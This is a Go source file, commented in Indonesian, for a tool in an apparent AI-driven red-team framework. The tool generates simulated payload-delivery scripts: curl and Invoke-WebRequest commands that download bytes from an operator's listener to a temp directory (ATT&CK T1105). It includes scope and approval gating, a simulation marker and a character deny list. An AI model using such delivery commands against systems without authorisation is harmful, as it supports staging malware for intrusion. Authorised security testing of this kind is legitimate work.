package tools

// payload_generate (red-team wave, spec #71 / ticket #72): generator
// artifact delivery deterministik — bash script, PowerShell script,
// fetch one-liner. Setiap artifact MEMBAWA simulation marker tanpa
// syarat (ADR 0002 + GLOSSARY "Delivery artifact"): ini DATA — tool
// ini tidak pernah mengeksekusi apa pun, dan artifact-nya sendiri
// hanya MEN-fetch (bytes to disk), tidak pernah pipe-to-shell:
// menjalankan file yang ter-fetch adalah keputusan manusia.
//
// URL fetch diinjeksi dari listener HIDUP di registry (id → URL +
// token via getListener) — model tidak pernah mengetik URL/strukturnya.
// Kelas offensive (ADR 0001): wajib program scope + persetujuan.

import (
	"context"
	"fmt"
	"os"
	"path/filepath"
	"sort"
	"strings"

	"agent1337/internal/registry"
)

// payloadArtifactMax batas ukuran artifact — templat tetap kecil; URL
// ekstrem dari listener tidak boleh menggembungkan konteks model.
const payloadArtifactMax = 8 << 10

// payloadMarker header simulation — ADA DI SEMUA artifact, tanpa opsi.
const payloadMarker = "# agent1337 SIMULATION — authorized targets only. Fetches bytes to disk; running the fetched file is a human decision."

// renderDeliveryArtifact fungsi MURNI: kind + URL + token + id →
// artifact. Deterministik; dipakai Run dan fuzz. URL/token di-interpolasi
// ke dalam string shell/PS — nilai dengan karakter pemecah kutip
// DITOLAK di sini, bukan di-escape: invariant fetch-only (ADR 0002)
// tidak boleh bergantung pada template yang bisa dibobol kutipan.
// (Nilai nyata dari registry: URL berbentuk tetap, token hex.)
func renderDeliveryArtifact(kind, fetchURL, token, listenerID string) (string, error) {
	for label, v := range map[string]string{"url": fetchURL, "token": token} {
		if strings.ContainsAny(v, "\"`$;&|<>\n\r") {
			return "", fmt.Errorf("nilai %s mengandung karakter tidak aman untuk artifact — tolak, jangan escape", label)
		}
	}
	var b strings.Builder
	switch kind {
	case "bash-script":
		b.WriteString("#!/bin/sh\n")
		b.WriteString(payloadMarker + "\n")
		b.WriteString("# ATT&CK T1105 simulation — fetch only.\n")
		fmt.Fprintf(&b, "curl -fsS -H \"X-Sim-Token: %s\" \"%s\" -o /tmp/agent1337-sim-%s.bin\n", token, fetchURL, listenerID)
	case "powershell-script":
		b.WriteString(payloadMarker + "\n")
		b.WriteString("# ATT&CK T1105 simulation — fetch only.\n")
		fmt.Fprintf(&b, "Invoke-WebRequest -Uri \"%s\" -Headers @{\"X-Sim-Token\"=\"%s\"} -OutFile \"$env:TEMP\\agent1337-sim-%s.bin\"\n", fetchURL, token, listenerID)
	case "one-liner":
		fmt.Fprintf(&b, "curl -fsS -H \"X-Sim-Token: %s\" \"%s\" -o /tmp/agent1337-sim-%s.bin %s\n", token, fetchURL, listenerID, payloadMarker)
	default:
		return "", fmt.Errorf("artifact %q tidak dikenal (pilihan: %s)", kind, knownPayloadKinds())
	}
	out := b.String()
	if len(out) > payloadArtifactMax {
		return "", fmt.Errorf("artifact %d byte melebihi batas %d", len(out), payloadArtifactMax)
	}
	return out, nil
}

// payloadKinds keluarga templat — satu sumber untuk enum manifest dan
// error Run; knownPayloadKinds mengembalikannya terurut.
func knownPayloadKinds() string {
	known := make([]string, 0, len(payloadKinds))
	for k := range payloadKinds {
		known = append(known, k)
	}
	sort.Strings(known)
	return strings.Join(known, ", ")
}

// payloadArtifactExt ekstensi file artifact per kind (untuk Workdir).
var payloadArtifactExt = map[string]string{
	"bash-script":       "sh",
	"powershell-script": "ps1",
	"one-liner":         "sh",
}
var payloadKinds = map[string]bool{
	"bash-script":       true,
	"powershell-script": true,
	"one-liner":         true,
}

// PayloadGenerate mengembalikan definisi tool `payload_generate`.
func PayloadGenerate() *registry.Tool {
	kinds := strings.Split(knownPayloadKinds(), ", ")

	return &registry.Tool{
		Name:        "payload_generate",
		Version:     "0.1.0",
		Category:    "utility",
		Kind:        registry.KindUtility,
		RiskLevel:   registry.RiskHigh,
		Offensive:   true, // kelas offensive (ADR 0001)
		InputKind:   registry.InputNone,
		Description: "Generate a SIMULATION delivery artifact deterministically — a bash script, PowerShell script, or fetch one-liner that downloads bytes from the operator's simulation listener to disk. Every artifact embeds the simulation marker; nothing is ever executed by this tool or by the artifact beyond fetching (ADR 0002). The fetch URL and token come from the running listener id — the model never invents them. Offensive-class: requires the project's loaded program scope and approval. The artifact is written to the task workdir as a file. Serve it with listener_control action=serve (token-gated fetch URL + hand-off one-liner).",
		Params: []registry.Param{
			{Name: "artifact", Type: registry.ParamEnum, Required: true, Enum: kinds,
				Description: "Artifact family: bash-script | powershell-script | one-liner"},
			{Name: "listener_id", Type: registry.ParamString, Required: true,
				Description: "Listener id from listener_control action=start — its URL and token are injected into the artifact"},
		},
		Run: runPayloadGenerate,
	}
}

func runPayloadGenerate(_ context.Context, in registry.Input, ev registry.Emitter) (registry.Output, error) {
	kind := strParam(in.Params, "artifact", "")
	listenerID := strParam(in.Params, "listener_id", "")
	if listenerID == "" {
		return registry.Output{}, fmt.Errorf("listener_id wajib — jalankan listener_control action=start dulu")
	}
	l, err := getListener(listenerID)
	if err != nil {
		return registry.Output{}, err
	}
	l.mu.Lock()
	fetchURL, token := l.url, l.token
	l.mu.Unlock()

	content, err := renderDeliveryArtifact(kind, fetchURL, token, listenerID)
	if err != nil {
		return registry.Output{}, err
	}

	// Counter via emitter: jalur ber-gate (selalu, untuk kelas offensive)
	// membaca counter dari DB.
	ev.Counter("artifact_bytes", int64(len(content)))

	// Artifact adalah FILE di workdir task (TOOLS.md §2) — bukan cuma
	// teks di konteks model; konten tetap masuk Fields (bounded) karena
	// itulah deliverable yang operator baca/salin.
	artName := "payload-" + listenerID + "." + payloadArtifactExt[kind]
	if err := os.WriteFile(filepath.Join(in.Workdir, artName), []byte(content), 0o600); err != nil {
		return registry.Output{}, err
	}

	return registry.Output{
		Artifacts: []registry.ArtifactRef{{Name: artName, Kind: "text", SizeBytes: int64(len(content))}},
		Summary: registry.SummarySpec{
			Tool:     "payload_generate",
			Status:   "ok",
			Counters: map[string]int64{"artifact_bytes": int64(len(content))},
			Fields: map[string]any{
				"artifact": kind, "listener_id": listenerID,
				"bytes": len(content), "content": content, "file": artName,
			},
			Notes: []string{
				fmt.Sprintf("artifact %s (%d byte) untuk listener %s — data saja: fetch to disk, eksekusi adalah keputusan manusia (ADR 0002)", kind, len(content), listenerID),
				"artifact tersimpan sebagai file di workdir task; host dengan listener_control action=serve (token-gated fetch URL + hand-off one-liner)",
			},
		},
	}, nil
}
